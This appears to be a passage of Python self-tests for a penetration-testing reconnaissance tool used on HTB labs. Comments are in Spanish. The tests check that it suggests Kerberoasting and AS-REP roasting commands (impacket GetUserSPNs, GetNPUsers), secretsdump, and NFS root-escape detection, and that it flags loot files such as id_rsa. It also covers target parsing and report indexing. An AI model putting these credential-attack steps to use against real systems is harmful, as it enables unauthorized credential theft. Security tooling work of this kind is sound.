    # el "GetNPUsers.py"/"GetUserSPNs.py" fijo de siempre. have()=False fuerza el fallback
    # manual de _try_clock_sync (determinista, sin tocar el reloj real de la máquina del test).
    globals()["_bin_with_sudo_fallback"] = lambda names, **kw: f"impacket-{names[0].split('-', 1)[-1]}" if names[0].startswith("impacket-") else None
    _real_have_kb = have
    globals()["have"] = lambda name: False
    try:
        _kb_fpr = fp_kerberos("10.0.0.1", [{"port": 88, "name": "kerberos-sec", "scripts": {}}],
                              [{"port": 88, "name": "kerberos-sec", "scripts": {}}], {}, False)
    finally:
        globals()["_bin_with_sudo_fallback"] = _real_bwsf
        globals()["have"] = _real_have_kb
    assert any("impacket-GetNPUsers " in n for n in _kb_fpr["next"]), _kb_fpr["next"]
    assert any("impacket-GetUserSPNs " in n for n in _kb_fpr["next"]), _kb_fpr["next"]
    assert not any("GetNPUsers.py" in n or "GetUserSPNs.py" in n for n in _kb_fpr["next"])
    # _try_clock_sync: ntpdate SÍ instalado + sudo -n OK → sincroniza SOLA, sin dejar la
    # sugerencia manual (ya no hace falta) y sin colgarse pidiendo contraseña (operador, HTB
    # real: "pon que siempre sincronice... si no hay cosas que no funcionarán").
    globals()["have"] = lambda name: name == "ntpdate"
    _real_rc_kb, _real_isroot_kb = run_capture, is_root
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, "11 Dec 03:00:00 ntpdate[1]: step time server 10.0.0.1 offset 0.123456 sec")
    globals()["is_root"] = lambda: False
    try:
        _kb_sync_ok = fp_kerberos("10.0.0.1", [{"port": 88, "name": "kerberos-sec", "scripts": {}}],
                                  [{"port": 88, "name": "kerberos-sec", "scripts": {}}], {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["is_root"] = _real_have_kb, _real_rc_kb, _real_isroot_kb
    assert any("sincronizado automáticamente" in t for _s, t in _kb_sync_ok["findings"]), _kb_sync_ok["findings"]
    # P3 (TEMA 3): el aviso advierte de que una HTTPS real posterior (NVD/--cve) puede fallar por
    # validez de certificado tras este cambio de reloj — no deja la causa como un fallo de red más.
    assert any("NVD" in t and "certificado" in t for _s, t in _kb_sync_ok["findings"]), _kb_sync_ok["findings"]
    assert not any(n.startswith("sudo ntpdate") for n in _kb_sync_ok["next"]), _kb_sync_ok["next"]
    assert any(c["cmd"] == "sudo -n ntpdate 10.0.0.1" for c in _kb_sync_ok["steps"]), _kb_sync_ok["steps"]
    # ntpdate instalado pero la sincronización falla (sin sudo cacheado/sin red NTP): se deja
    # la sugerencia manual de siempre, como antes de este cambio.
    globals()["have"] = lambda name: name == "ntpdate"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (1, "sudo: a password is required")
    globals()["is_root"] = lambda: False
    try:
        _kb_sync_fail = fp_kerberos("10.0.0.1", [{"port": 88, "name": "kerberos-sec", "scripts": {}}],
                                    [{"port": 88, "name": "kerberos-sec", "scripts": {}}], {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["is_root"] = _real_have_kb, _real_rc_kb, _real_isroot_kb
    assert not any("sincronizado automáticamente" in t for _s, t in _kb_sync_fail["findings"])
    assert any("sincronización automática falló" in n for n in _kb_sync_fail["next"]), _kb_sync_fail["next"]

    # fp_adws: puerto 9389 (mc-nmf) → finding de DC + next-steps (PowerShell AD + SoaPy).
    # Caso con LDAP TAMBIÉN abierto en el host: ADWS es redundante con fp_ldap → severidad
    # 'info', RSAT primero en next (comportamiento de siempre).
    _adws_fpr = fp_adws("10.0.0.1", [{"port": 9389, "name": "mc-nmf", "scripts": {}}],
                         [{"port": 9389, "name": "mc-nmf", "scripts": {}},
                          {"port": 389, "name": "ldap", "scripts": {}}], {}, False)
    assert any("Domain Controller" in t for _s, t in _adws_fpr["findings"]), _adws_fpr["findings"]
    assert any(s == "info" for s, _t in _adws_fpr["findings"]), _adws_fpr["findings"]
    assert _adws_fpr["next"][0].startswith("Import-Module ActiveDirectory"), _adws_fpr["next"]
    assert any("Get-ADUser" in n for n in _adws_fpr["next"]), _adws_fpr["next"]
    # #34: el binario es 'SOAPy' con mayúsculas (pyproject [tool.poetry.scripts]); 'soapy' falla en Linux.
    assert any("SOAPy DOMINIO/USER" in n for n in _adws_fpr["next"]), _adws_fpr["next"]
    assert not any(re.search(r"\bsoapy ", n) for n in _adws_fpr["next"]), _adws_fpr["next"]
    assert any("logangoins/SOAPy" in n for n in _adws_fpr["next"]), _adws_fpr["next"]
    _adws_fpr2 = fp_adws("10.0.0.1", [{"port": 9389, "name": "mc-nmf", "scripts": {}}],
                         [{"port": 9389, "name": "mc-nmf", "scripts": {}},
                          {"port": 389, "name": "ldap", "scripts": {}}], {}, False, domain="corp.local")
    assert any("SOAPy corp.local/USER" in n for n in _adws_fpr2["next"]), _adws_fpr2["next"]

    # Caso SIN LDAP entre los services del host (nxc no tiene protocolo 'adws' — confirmado en
    # el código fuente real de NetExec: nxc/protocols/ solo trae ftp/ldap/mssql/nfs/rdp/smb/
    # ssh/vnc/winrm/wmi): aquí ADWS deja de ser redundante con fp_ldap → severidad 'media' y
    # SOAPy antepuesto (primer next-step) en vez de la nota de RSAT.
    _adws_noldap = fp_adws("10.0.0.1", [{"port": 9389, "name": "mc-nmf", "scripts": {}}],
                            [{"port": 9389, "name": "mc-nmf", "scripts": {}}], {}, False)
    assert any("Domain Controller" in t for _s, t in _adws_noldap["findings"]), _adws_noldap["findings"]
    assert any(s == "media" and "SIN LDAP" in t for s, t in _adws_noldap["findings"]), _adws_noldap["findings"]
    assert not any(s == "info" for s, _t in _adws_noldap["findings"]), _adws_noldap["findings"]
    assert _adws_noldap["next"][0].startswith("pipx install"), _adws_noldap["next"]
    assert any("aquí LDAP no está disponible" in n for n in _adws_noldap["next"]), _adws_noldap["next"]

    # _secretsdump_bin: el nombre de apt ('impacket-secretsdump') va PRIMERO — confirmado
    # contra un Kali real que no tiene 'secretsdump.py' así en el PATH (ver _impacket_suggest_bin
    # más arriba, mismo hallazgo). Antes se miraba al revés; seguía acertando por el fallback,
    # pero probar primero el que de verdad suele estar ahorra una consulta al PATH de más.
    _bwsf_calls = []
    globals()["_bin_with_sudo_fallback"] = lambda names, **kw: (_bwsf_calls.append(names), None)[1]
    try:
        _secretsdump_bin()
        assert _bwsf_calls[-1] == ("impacket-secretsdump", "secretsdump.py"), _bwsf_calls[-1]
    finally:
        globals()["_bin_with_sudo_fallback"] = _real_bwsf

    # NFS: detección de no_root_squash (root escape) y exports escribibles
    nfs_out = ("NFS 10.0.0.1 60515 X [*] Supported NFS versions: (3, 4) (root escape:True)\n"
               "NFS 10.0.0.1 60515 X 65534 rw- 3.3GB/3.9GB /var/nfs 10.0.0.0/8\n"
               "NFS 10.0.0.1 60515 X 65534 r-- 3.3GB/3.9GB /mnt/ro 10.0.0.0/8")
    assert re.search(r"root escape:\s*True", nfs_out, re.I)
    assert re.findall(r"\b(rw-|r--)\s+\S+\s+(/\S+)", nfs_out) == [("rw-", "/var/nfs"), ("r--", "/mnt/ro")]
    assert _SMB_LOOT_RE.search("id_rsa") and not _SMB_LOOT_RE.search("readme.md")
    # multi-objetivo: expansión de IP / CIDR / rango / dedupe / comentarios (sin DNS)
    assert expand_targets(["10.10.10.5"]) == [("10.10.10.5", "")]
    assert expand_targets(["10.10.10.0/30"]) == [("10.10.10.1", ""), ("10.10.10.2", "")]
    assert expand_targets(["10.10.10.1-3"]) == [("10.10.10.1", ""), ("10.10.10.2", ""), ("10.10.10.3", "")]
    assert expand_targets(["10.10.10.5", "10.10.10.5"]) == [("10.10.10.5", "")]
    assert expand_targets(["# comentario", "", "  "]) == []
    # BUG real (confirmado con '172.16.6.3,50' — la coma parte el spec en dos y '50' llega
    # suelto a expand_targets): socket.gethostbyname() hereda el truco de inet_aton() que
    # interpreta un token puramente numérico como un entero empaquetado ('50' -> '0.0.0.50',
    # '172.50' -> '172.0.0.50') — un objetivo fantasma que gastaba un escaneo entero de 12
    # minutos y dejaba una carpeta 0.0.0.50/ de basura. Sin mockear gethostbyname: estos
    # tokens deben descartarse ANTES de intentar resolverlos, así que un gethostbyname real
    # (si el fix fallara y SÍ se llamara) haría saltar esto por red real en vez de colarse.
    assert expand_targets(["50"]) == []
    assert expand_targets(["172.50"]) == []
    assert expand_targets(["0x32"]) == []
    assert expand_targets(["172.16.6.3,50".split(",")[1]]) == []   # el caso real exacto
    # BUG real (confirmado): un CIDR enorme por error de tecleo (p. ej. '/0' en vez de una
    # máscara real) hacía que list(net.hosts()) intentara materializar ~4e9 direcciones IPv4
    # en memoria antes de escanear nada — sin guard, esto cuelga/OOM-ea el proceso en vez de
    # avisar y descartar el spec como inválido (igual que cualquier otro target mal formado).
    assert expand_targets(["0.0.0.0/0"]) == []
    assert expand_targets(["10.0.0.0/8"]) == []          # 16M hosts: también por encima del tope
    assert len(expand_targets(["10.0.0.0/16"])) == 65534   # /16 (65 534 hosts): justo en el tope, SÍ se expande
    # Fase 0 (ping-sweep): qué specs son "multi-host" (podables) y qué IPs salen de ellos.
    assert _is_multihost_spec("10.0.0.0/24") is True
    assert _is_multihost_spec("10.0.0.1-5") is True
    assert _is_multihost_spec("10.0.0.5") is False       # IP suelta: nunca se poda
    assert _is_multihost_spec("10.0.0.5/32") is False    # /32: una sola IP, tampoco
    assert _is_multihost_spec("host.htb") is False       # hostname: nunca se poda
    # _sweepable_ips: SOLO las IPs del CIDR/rango; la IP suelta escrita a mano queda fuera.
    assert _sweepable_ips(["10.0.0.0/30", "1.2.3.4"]) == {"10.0.0.1", "10.0.0.2"}
    assert _sweepable_ips(["10.0.0.1-3"]) == {"10.0.0.1", "10.0.0.2", "10.0.0.3"}
    assert _sweepable_ips(["1.2.3.4", "host.htb"]) == set()
    # _parse_sweep_up: se queda solo con los 'Status: Up' de la salida greppable de -sn.
    _gn = ("Host: 192.168.1.50 ()\tStatus: Up\n"
           "Host: 192.168.1.51 ()\tStatus: Down\n"
           "Host: 192.168.1.60 (foo)\tStatus: Up")
    assert _parse_sweep_up(_gn) == {"192.168.1.50", "192.168.1.60"}
    assert _parse_sweep_up("") == set()
    # dedupe por (ip, nombre): dos hostnames DISTINTOS a la MISMA IP (WAF/CDN anycast)
    # se conservan los dos — antes, dedup por ip a secas, se perdía uno en silencio.
    # Sin red: fijamos la resolución a una IP fija.
    _real_ghbn = socket.gethostbyname
    socket.gethostbyname = lambda h: "1.2.3.4"
    try:
        assert expand_targets(["a.example.com", "b.example.com"]) == \
            [("1.2.3.4", "a.example.com"), ("1.2.3.4", "b.example.com")]
    finally:
        socket.gethostbyname = _real_ghbn
    # target_folders: namespacea la carpeta SOLO cuando dos objetivos comparten ip —
    # el caso normal (una ip, un objetivo) conserva la carpeta de siempre (la ip a secas).
    assert target_folders([("10.10.10.5", ""), ("10.10.10.6", "foo.htb")]) == \
        {("10.10.10.5", ""): "10.10.10.5", ("10.10.10.6", "foo.htb"): "10.10.10.6"}
    # colisión IP suelta + hostname al mismo ip: la IP suelta conserva su carpeta de
    # siempre, solo el hostname se namespacea (no sorprende al caso de un único objetivo).
    assert target_folders([("1.2.3.4", ""), ("1.2.3.4", "vhost.site.com")]) == \
        {("1.2.3.4", ""): "1.2.3.4", ("1.2.3.4", "vhost.site.com"): "1.2.3.4_vhost.site.com"}
    # colisión de dos hostnames (el caso real: CDN/anycast) → los dos namespaced y distintos
    _tf = target_folders([("1.2.3.4", "a.example.com"), ("1.2.3.4", "b.example.com")])
    assert _tf[("1.2.3.4", "a.example.com")] == "1.2.3.4_a.example.com"
    assert _tf[("1.2.3.4", "b.example.com")] == "1.2.3.4_b.example.com"
    # saneado: sin barras en el nombre → ninguna carpeta puede escapar de <outdir>/
    _tf2 = target_folders([("5.6.7.8", ""), ("5.6.7.8", "weird/../host:name")])
    assert "/" not in _tf2[("5.6.7.8", "weird/../host:name")]
    # ~/.palantirrc: flags por defecto (varios por línea, '#' comenta)
    with tempfile.NamedTemporaryFile("w", suffix=".palantirrc", delete=False, encoding="utf-8") as f:
        f.write("--no-fuzz --profile big   # mis defaults\n--top\n# línea comentada entera\n")
        rcp = f.name
    assert _load_rc_args(rcp) == ["--no-fuzz", "--profile", "big", "--top"]
    os.unlink(rcp)
    assert _load_rc_args("/no/existe/.palantirrc") == []

    # --tcp-connect: CONNECT=True fuerza connect scan (-sT) pase lo que pase con root
    _sc = CONNECT
    globals()["CONNECT"] = True
    assert scan_type() == "-sT"
    globals()["CONNECT"] = False
    assert scan_type() in ("-sS", "-sT")
    globals()["CONNECT"] = _sc

    # footprint_web_slow: si ninguno de los 4 flags lentos está encendido, es un
    # no-op de coste cero — no toca los footprints que le pasen (puro, sin red).
    _ns, _nn, _nc, _nr = NIKTO, NUCLEI, CMS_SCAN, CRAWL
    globals()["NIKTO"] = globals()["NUCLEI"] = globals()["CMS_SCAN"] = globals()["CRAWL"] = False
    _dummy_fp = [_fp("web", "Web http://:80", [80])]
    _dummy_fp[0]["findings"].append(("info", "marcador — no debe tocarse"))
    _before = json.dumps(_dummy_fp)
    footprint_web_slow("10.0.0.1", [{"port": 80}], _dummy_fp, {}, {}, False, hostname=None)
    assert json.dumps(_dummy_fp) == _before   # ni un finding/step tocado
    globals()["NIKTO"], globals()["NUCLEI"], globals()["CMS_SCAN"], globals()["CRAWL"] = _ns, _nn, _nc, _nr

    # --jobs: salida etiquetada por hilo (_TaggedStdout) y commands.log thread-local
    import io as _io
    real = _io.StringIO()
    tg = _TaggedStdout(real)
    _TLS.tag = "[X] "
    tg.write("uno\ndos\n")
    _TLS.tag = ""
    tg.write("plano\n")
    assert real.getvalue() == "[X] uno\n[X] dos\nplano\n", real.getvalue()
    d1, d2 = Path(tempfile.mkdtemp()), Path(tempfile.mkdtemp())
    def _wlog(d, msg):
        _set_commands_log(d / "commands.log"); _log(msg)
    t1 = threading.Thread(target=_wlog, args=(d1, "cmdA"))
    t2 = threading.Thread(target=_wlog, args=(d2, "cmdB"))
    t1.start(); t2.start(); t1.join(); t2.join()
    assert (d1 / "commands.log").read_text().strip() == "cmdA"
    assert (d2 / "commands.log").read_text().strip() == "cmdB"
    _set_commands_log(None)   # no dejar el log del hilo principal apuntando a un tmp

    # write_index: agrega lo que cada carpeta YA escribió en su findings.json (no reescanea
    # nada); el objetivo sin findings.json se señala (con error.log si lo tiene) sin romper
    # el resto del índice.
    _idx_dir = Path(tempfile.mkdtemp())
    (_idx_dir / "10.10.10.5").mkdir()
    (_idx_dir / "10.10.10.5" / "findings.json").write_text(json.dumps({
        "ports": [{"port": 80}, {"port": 445}],
        "findings": [{"sev": "alta", "text": "x"}, {"sev": "info", "text": "y"}],
        "generated": "2026-10-13 10:00",
    }), encoding="utf-8")
    (_idx_dir / "10.10.10.6").mkdir()
    (_idx_dir / "10.10.10.6" / "error.log").write_text("boom", encoding="utf-8")
    # 10.10.10.7: SIN nombre por CLI, pero el propio escaneo descubrió el hostname (SMB/LDAP/
    # DNS) — el índice debe mostrarlo igual que ya hace cada report.md individual (misma
    # clave "domains"), sin que haga falta habérselo dado a mano en el target.
    (_idx_dir / "10.10.10.7").mkdir()
    (_idx_dir / "10.10.10.7" / "findings.json").write_text(json.dumps({
        "ports": [{"port": 445}], "findings": [], "domains": ["dc01.nexura.htb", "nexura.htb"],
        "generated": "2026-10-22 17:52",
    }), encoding="utf-8")
    # 10.10.10.8: nombre dado por CLI (--vhost/--targets), persistido en el JSON por
    # write_reports (campo "name") — el índice debe preferirlo sobre "domains".
    (_idx_dir / "10.10.10.8").mkdir()
    (_idx_dir / "10.10.10.8" / "findings.json").write_text(json.dumps({
        "target": "10.10.10.8", "name": "bar.htb",
        "ports": [{"port": 22}], "findings": [], "generated": "2026-10-24 09:00",
    }), encoding="utf-8")
    write_index(str(_idx_dir))   # sin targets/folders: lee del disco, acumulativo entre runs
    _idx_html = (_idx_dir / "index.html").read_text(encoding="utf-8")
    assert '10.10.10.5/report.html">10.10.10.5</a>' in _idx_html   # el que SÍ tiene informe, enlazado
    assert "10.10.10.6" in _idx_html and "ver error.log" in _idx_html   # el que falló, señalado
    assert "10.10.10.7 (dc01.nexura.htb, nexura.htb)" in _idx_html   # hostname DESCUBIERTO, sin --targets/nombre explícito
    assert "10.10.10.8 (bar.htb)" in _idx_html   # nombre explícito persistido en el JSON
    assert "4 objetivos" in _idx_html
    # Una 2ª llamada sobre el MISMO outdir (otra sesión, otro objetivo) sigue mostrando
    # los 4 anteriores — el índice es del outdir, no del run que lo generó.
    (_idx_dir / "10.10.10.9").mkdir()
    (_idx_dir / "10.10.10.9" / "findings.json").write_text(json.dumps({
        "target": "10.10.10.9", "ports": [], "findings": [], "generated": "2026-10-24 09:05",
    }), encoding="utf-8")
    write_index(str(_idx_dir))
    _idx_html2 = (_idx_dir / "index.html").read_text(encoding="utf-8")
    assert "5 objetivos" in _idx_html2 and "10.10.10.9" in _idx_html2 and "10.10.10.5" in _idx_html2

    # Regresión REAL (un run real contra un DC con 2 hostnames descubiertos salía TRIPLICADO
    # en el índice, los 3 con el mismo findings.json/puertos/hora): un symlink de hostname
    # (ver _make_hostname_symlinks, justo abajo) apuntando a una carpeta YA indexada NO debe
    # sumar una fila más — Path.is_dir() sigue symlinks, así que sin filtrarlos explícitamente
    # 'dc01.nexura.htb' colaba como un objetivo aparte con el MISMO findings.json.
    (_idx_dir / "dc01.nexura.htb").symlink_to(_idx_dir / "10.10.10.7", target_is_directory=True)
    (_idx_dir / "nexura.htb").symlink_to(_idx_dir / "10.10.10.7", target_is_directory=True)
    write_index(str(_idx_dir))
    _idx_html3 = (_idx_dir / "index.html").read_text(encoding="utf-8")
    assert "5 objetivos" in _idx_html3   # NO "7 objetivos" — los symlinks no cuentan aparte
    assert _idx_html3.count("10.10.10.7/report.html") == 1   # un solo enlace a esa carpeta, no tres
    assert "dc01.nexura.htb/report.html" not in _idx_html3 and "nexura.htb/report.html" not in _idx_html3

    # BUG real (confirmado con un run real: un primer escaneo con sudo, luego uno sin sudo,
    # 'no pude escribir el índice: [Errno 13] Permission denied'): chown_dirs/chown_results dan
    # la propiedad de las CARPETAS al usuario real bajo sudo, pero nunca de index.html en sí
    # (vive en el outdir padre, fuera de cualquier 'base' de un objetivo) — write_index() ahora
    # se lo da expresamente a quien corresponda cada vez que lo escribe.
    _idx_chown_calls = []
    _real_chown_idx = _chown_real
    globals()["_chown_real"] = lambda path, ids=None: _idx_chown_calls.append(str(path))
    try:
        write_index(str(_idx_dir))
    finally:
        globals()["_chown_real"] = _real_chown_idx
    assert _idx_chown_calls and _idx_chown_calls[0] == str(_idx_dir / "index.html")
    # Si falla con PermissionError (justo el síntoma real), el aviso da el comando exacto para
    # arreglarlo — no el genérico de cualquier otro OSError.
    import contextlib as _cl_idx
    import io as _io_idx
    _real_wt = Path.write_text
    Path.write_text = lambda self, *a, **kw: (_ for _ in ()).throw(PermissionError(13, "Permission denied"))
    _idx_buf = _io_idx.StringIO()
    with _cl_idx.redirect_stderr(_idx_buf):
        write_index(str(_idx_dir))
    Path.write_text = _real_wt
    assert "sudo chown" in _idx_buf.getvalue() and str(_idx_dir / "index.html") in _idx_buf.getvalue()

    # _make_hostname_symlinks: symlink de conveniencia por hostname ESPECÍFICO, nunca por el
    # dominio base a secas (lo comparten todas las cajas del dominio AD y se pisarían).
    _sym_dir = Path(tempfile.mkdtemp())
    (_sym_dir / "10.10.10.11").mkdir()
    _make_hostname_symlinks(str(_sym_dir), "10.10.10.11", ["dc01.nexura.htb", "nexura.htb"])
    assert (_sym_dir / "dc01.nexura.htb").is_symlink()
    assert (_sym_dir / "dc01.nexura.htb").resolve() == (_sym_dir / "10.10.10.11").resolve()
    assert not (_sym_dir / "nexura.htb").exists()             # dominio base: NO symlinkeado
    _make_hostname_symlinks(str(_sym_dir), "10.10.10.11", ["dc01.nexura.htb"])   # re-run/--resume: idempotente
    assert (_sym_dir / "dc01.nexura.htb").is_symlink()
    # otra caja intenta registrar el MISMO hostname (raro, pero no debe pisar el symlink ajeno)
    (_sym_dir / "10.10.10.12").mkdir()
    _make_hostname_symlinks(str(_sym_dir), "10.10.10.12", ["dc01.nexura.htb"])
    assert (_sym_dir / "dc01.nexura.htb").resolve() == (_sym_dir / "10.10.10.11").resolve()   # intacto
    # F6 (operador real, tombwatcher): los artefactos DNS de AD (DomainDnsZones/ForestDnsZones/
    # _msdcs) NO deben dejar carpeta-symlink fantasma (parecían objetivos aparte en htb/). dc01 sí.
    _make_hostname_symlinks(str(_sym_dir), "10.10.10.11",
                            ["domaindnszones.nexura.htb", "forestdnszones.nexura.htb", "_msdcs.nexura.htb", "dc01.nexura.htb"])
    assert not (_sym_dir / "domaindnszones.nexura.htb").exists(), "artefacto DNS de AD no debe tener symlink"
    assert not (_sym_dir / "forestdnszones.nexura.htb").exists()
    assert not (_sym_dir / "_msdcs.nexura.htb").exists()
    assert (_sym_dir / "dc01.nexura.htb").is_symlink()           # el host real sí sigue teniendo su acceso directo

    # F5 (operador real, --resume): ningún subproceso puede COLGAR el run pidiendo algo por teclado
    # (un 'Password:' heredaba la terminal). run_capture/run/_run_capture_retry lanzan con
    # stdin=/dev/null → un comando que lea stdin recibe EOF al instante, no se queda esperando.
    _f5_rc, _f5_out = run_capture([sys.executable, "-c",
        "import sys; sys.stdout.write('EOF' if sys.stdin.read()=='' else 'HANG')"], timeout=10)
    assert _f5_rc == 0 and _f5_out == "EOF", (_f5_rc, _f5_out)   # leyó EOF, no se colgó ni recibió datos
    _f5_rc2, _f5_out2 = _run_capture_retry([sys.executable, "-c",
        "import sys; sys.stdout.write('EOF' if sys.stdin.read()=='' else 'HANG')"], timeout=10)
    assert _f5_rc2 == 0 and _f5_out2 == "EOF", (_f5_rc2, _f5_out2)

    # _hosts_has: ¿un hostname ya está en /etc/hosts como TOKEN completo? (no subcadena)
    _ht = "127.0.0.1 localhost\n172.16.7.3 dc01.inlanefreight.local inlanefreight.local\n# 10.0.0.9 commented.htb\n"
    assert _hosts_has("dc01.inlanefreight.local", _ht)
    assert _hosts_has("inlanefreight.local", _ht)            # apex, presente como token propio
    assert _hosts_has("INLANEFREIGHT.LOCAL", _ht)            # case-insensitive
    assert not _hosts_has("commented.htb", _ht)              # en un comentario: NO cuenta
    assert not _hosts_has("lanefreight.local", _ht)          # subcadena de otro token: NO es falso positivo
    # el bug viejo: 'inlanefreight.local' NO debe darse por presente solo por estar 'sub.inlanefreight.local'
    assert not _hosts_has("inlanefreight.local", "172.16.7.9 sub.inlanefreight.local\n")

    # B11: con ip=, una entrada del MISMO FQDN pero con OTRA ip (otro engagement, o la IP del
    # lab cambió) ya NO cuenta como "está" — antes _maybe_add_krb5_hosts_entry se fiaba solo del
    # nombre y el krb5.conf del reintento Kerberos acababa apuntando al KDC viejo, en silencio.
    assert _hosts_has("dc01.inlanefreight.local", _ht, ip="172.16.7.3")           # misma ip: sigue contando
    assert not _hosts_has("dc01.inlanefreight.local", _ht, ip="10.10.10.10")      # otra ip: ya no
    assert _hosts_has("dc01.inlanefreight.local", _ht)                           # sin ip=: comportamiento de siempre

    # --resume real: _ports_signature + _resume_reuse_ok deciden si footprint/searchsploit/
    # creds por defecto se reutilizan del findings.json anterior en vez de repetirse.
    _svcs_a = [{"port": 445, "proto": "tcp"}, {"port": 53, "proto": "udp"}]
    _svcs_b = [{"port": 53, "proto": "udp"}, {"port": 445, "proto": "tcp"}]       # mismo conjunto, otro orden
    _svcs_c = [{"port": 445, "proto": "tcp"}, {"port": 3389, "proto": "tcp"}]     # puertos DISTINTOS
    assert _ports_signature(_svcs_a) == _ports_signature(_svcs_b)
    assert _ports_signature(_svcs_a) != _ports_signature(_svcs_c)
    _prev_findings = {"ports": _svcs_a, "phases_done": ["footprint", "searchsploit", "creds_default"]}
    assert _resume_reuse_ok(True, _prev_findings, False, _svcs_b) is True     # --resume, sin re-escaneo, mismos puertos
    assert _resume_reuse_ok(False, _prev_findings, False, _svcs_b) is False   # sin --resume: nunca se reutiliza
    assert _resume_reuse_ok(True, None, False, _svcs_b) is False             # sin findings.json anterior
    assert _resume_reuse_ok(True, _prev_findings, True, _svcs_b) is False    # algún nmap SÍ re-escaneó de verdad
    assert _resume_reuse_ok(True, _prev_findings, False, _svcs_c) is False   # puertos distintos: no reutilizable

    # reuse_banners_from_prev: en --resume con los mismos puertos, Fase 4 reutiliza los banners
    # del findings.json anterior en vez de re-abrir sockets en vivo (la única fase que seguía
    # haciendo red de verdad en un --resume). Empareja por (puerto, proto); un puerto nuevo
    # conserva lo que ya trajera.
    _rb_prev = {"ports": [{"port": 22, "proto": "tcp", "banner": "SSH-2.0-OpenSSH_8.9"},
                          {"port": 80, "proto": "tcp", "banner": "HTTP/1.1 200 OK"}]}
    _rb_svcs = [{"port": 22, "proto": "tcp", "banner": ""},
                {"port": 80, "proto": "tcp", "banner": ""},
                {"port": 445, "proto": "tcp", "banner": "YA-TENGO"}]   # no estaba antes: no se toca
    import contextlib as _ctx_rb
    import io as _io_rb
    with _ctx_rb.redirect_stdout(_io_rb.StringIO()):
        reuse_banners_from_prev(_rb_svcs, _rb_prev)
    assert _rb_svcs[0]["banner"] == "SSH-2.0-OpenSSH_8.9"   # reutilizado del run anterior
    assert _rb_svcs[1]["banner"] == "HTTP/1.1 200 OK"
    assert _rb_svcs[2]["banner"] == "YA-TENGO"              # puerto nuevo: conserva lo suyo, sin red

    # _load_prev_findings: None si no hay fichero o está corrupto (fallback seguro: todo de cero)
    _lpf_dir = Path(tempfile.mkdtemp())
    assert _load_prev_findings(_lpf_dir) is None
    (_lpf_dir / "findings.json").write_text("{not valid json", encoding="utf-8")
    assert _load_prev_findings(_lpf_dir) is None

    # _confirm_fresh_scan_overwrite: operator-reported en vivo (dos veces seguidas, "se me olvida
    # poner --resume y me borra todo") — avisa/pregunta si `base` ya tiene un escaneo anterior y
    # el run actual NO lleva --resume. --resume o sin findings.json previo: sigue sin más (True),
    # SIN llegar a leer isatty/input (nada que confirmar).
    class _FakeArgs:
        def __init__(self, resume=False, noninteractive=False):
            self.resume = resume
            if noninteractive:
                self._noninteractive = True
    _cfso_dir = Path(tempfile.mkdtemp())
    assert _confirm_fresh_scan_overwrite(_cfso_dir, _FakeArgs(resume=True)) is True   # --resume
    assert _confirm_fresh_scan_overwrite(_cfso_dir, _FakeArgs()) is True             # sin escaneo previo
    (_cfso_dir / "findings.json").write_text(
        json.dumps({"generated": "2026-01-01 00:00", "ports": []}), encoding="utf-8")
    # Con escaneo previo mas SIN --resume y SIN terminal (uso no interactivo/scripts, --jobs): se
    # avisa pero NO se bloquea — mismo criterio que preflight()/maybe_add_hosts (nunca un prompt
    # que nadie va a responder). Se fuerza isatty=False en vez de mockear input().
    _real_isatty_cfso = sys.stdin.isatty
    sys.stdin.isatty = lambda: False
    try:
        assert _confirm_fresh_scan_overwrite(_cfso_dir, _FakeArgs()) is True
        assert _confirm_fresh_scan_overwrite(_cfso_dir, _FakeArgs(noninteractive=True)) is True
    finally:
        sys.stdin.isatty = _real_isatty_cfso

    # write_reports: si RENDERIZAR un informe peta (bug tipo TypeError/KeyError), no debe abortar el
    # resto — sobre todo findings.json. Regresión del crash de _all_findings con findings-lista en --resume.
    import contextlib as _ctx
    import io as _io
    _wr_dir = Path(tempfile.mkdtemp())
    _wr_svc = [{"port": 80, "proto": "tcp", "name": "http", "product": "Apache", "version": "2.4",
                "extrainfo": "", "banner": "", "scripts": {}}]
    _real_bh = build_html
    globals()["build_html"] = lambda *a, **k: (_ for _ in ()).throw(RuntimeError("render boom"))
    try:
        with _ctx.redirect_stdout(_io.StringIO()), _ctx.redirect_stderr(_io.StringIO()):
            write_reports(_wr_dir, "1.2.3.4", _wr_svc, {}, [], [], [], {}, [], "x.htb",
                          quiet=True, phases_done=[])
    finally:
        globals()["build_html"] = _real_bh
    assert (_wr_dir / "findings.json").is_file()      # el JSON se escribió pese al fallo del HTML
    assert not (_wr_dir / "report.html").is_file()    # el HTML petó y se saltó, sin tumbar el resto

    # write_reports NO serializa claves internas '_'-prefijadas en footprints[] de findings.json:
    # metadata transitoria (_cmd_for de _attach_cmd, _ldap_signing_disabled de nxc_auth,
    # _pending_kerbrute…) que antes se filtraba al JSON (bug #26: _ldap_signing_disabled aparecía
    # en footprints[] del findings.json real). Lo PÚBLICO (findings/next/…) queda intacto y el
    # footprint VIVO no se muta (se copia a un dict nuevo).
    _ser_dir = Path(tempfile.mkdtemp())
    _ser_fp = {"proto": "ldap", "title": "LDAP", "ports": [389], "steps": [],
               "findings": [("info", "x")], "next": ["cmd A"], "missing": [],
               "_ldap_signing_disabled": True, "_cmd_for": {"x": ["cmd A"]},
               "_pending_kerbrute": {"ip": "1.2.3.4"}}
    globals()["build_html"] = lambda *a, **k: None
    try:
        with _ctx.redirect_stdout(_io.StringIO()), _ctx.redirect_stderr(_io.StringIO()):
            write_reports(_ser_dir, "1.2.3.4", _wr_svc, {}, [_ser_fp], [], [], {}, [], None,
                          quiet=True, phases_done=[])
    finally:
        globals()["build_html"] = _real_bh
    _ser_fp_out = json.loads((_ser_dir / "findings.json").read_text())["footprints"][0]
    assert not any(k.startswith("_") for k in _ser_fp_out), list(_ser_fp_out)
    assert _ser_fp_out["findings"] == [["info", "x"]] and _ser_fp_out["next"] == ["cmd A"]
    assert "_cmd_for" in _ser_fp and "_ldap_signing_disabled" in _ser_fp   # el footprint vivo intacto
    # El enlace hallazgo→comando SÍ se persiste (bajo 'cmd_for', sin guion bajo) para que --resume lo
    # recupere; la demás metadata interna ('_ldap_signing_disabled', '_pending_kerbrute') NO.
    assert _ser_fp_out.get("cmd_for") == {"x": ["cmd A"]}, _ser_fp_out
    assert "_ldap_signing_disabled" not in _ser_fp_out and "_pending_kerbrute" not in _ser_fp_out
    # round-trip: _norm_fp restaura 'cmd_for' → '_cmd_for' (y quita la clave pública) al recargar
